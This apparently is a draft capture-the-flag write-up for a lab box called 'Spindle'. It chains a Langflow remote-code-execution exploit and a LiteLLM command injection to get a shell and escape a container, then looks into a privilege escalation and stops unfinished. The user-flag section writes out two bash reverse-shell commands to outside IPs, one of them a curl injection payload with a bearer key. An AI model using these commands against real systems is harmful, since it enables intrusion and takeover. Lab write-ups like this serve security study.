---
title: "Spindle"
platform: "HTB"
difficulty: "Easy"
summary: "A Langflow RCE (CVE-2026-9198) gives a shell in a container, and a LiteLLM 1.83.3 command injection through its MCP connection-test endpoint (CVE-2026-42271) escapes to the host; root is still in progress."
tags: []
order: 9
draft: true
autosync: true
sourceHash: "e300464c54644558"
---

## User Flag
- Recon:
    - ![image](./img-01.png)
- Visiting the web:
    - ![image](./img-02.png)
- We are greeted with the `LangFlow` system, so let's straight up check for the version and find CVEs
    - ![image](./img-03.png)
- Of course there is a RCE CVE (2026-9198) and a POC for this: https://www.exploit-db.com/exploits/52675
- Using it with a revshell payload:
    - `python3 exploit.py -u http://spindle.htb -c 'bash -c "bash -i >& /dev/tcp/10.10.16.245/4444 0>&1"'`
    - ![image](./img-04.png)
- Let's do lateral mvmt now:
    - ![image](./img-05.png)
- Found a secret key that might be useful later, also with `env`
    - ![image](./img-06.png)
- In this env, we see that the `OPENAI_API_BASE` is `172.17.0.1:4000`, I tried to do port forward but literally no tools can be used on the target, and no egress too.
- We can also understand that we are in a container, which LiteLLM is our route off the container onto the host, we can know this from curling the endpoint
    - ![image](./img-07.png)
- So this is a docker escape scenario
- If we curl the info endpoint
    - ![image](./img-08.png)
- We see that LiteLLM has a version of `1.83.3`, hmm, another CVE? (CVE-2026-42271)? https://horizon3.ai/attack-research/vulnerabilities/cve-2026-42271-chained-with-cve-2026-48710/ has a great article on this
- ![image](./img-09.png)
- Remember in the `env` we see that there's a key? If this endpoint is vulnerable to command injection, maybe we can send this:
```bash
curl -s -X POST http://172.17.0.1:4000/mcp-rest/test/connection \
  -H "Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872" \
  -H "Content-Type: application/json" \
  -d '{"transport":"stdio","command":"/bin/bash","args":["-c","bash -i >& /dev/tcp/10.10.14.5/443 0>&1"]}'
```
- start up a listener and bingo! we have escaped
- ![image](./img-10.png)

## Root Flag
- We see a docker.socks, know that docker daemon runs as root, so if we can talk to this socket and tell it to make a container and mount the host's `/` in it we can have root
- But connection failed
    - ![image](./img-11.png)
- `sudo -l` fails
- `find / -perm -4000 -type f 2>/dev/null`
    - ![image](./img-12.png)
- Ok, what stands out to me is `/usr/bin/sudo.ws`, and `/usr/bin/ntfs-3g` is a well-known problematic binary
- `sudo.ws` turns out to be version safe, what about `ntfs-3g`?
    - ![image](./img-13.png)
- Looks pretty old! Are there any CVEs?
    - ![image](./img-14.png)
- What a CVE heavy box!
- Let's see if we can be root using this
- It is... incredibly difficult, no PoC is available now, and will an easy box really ask for this?
-
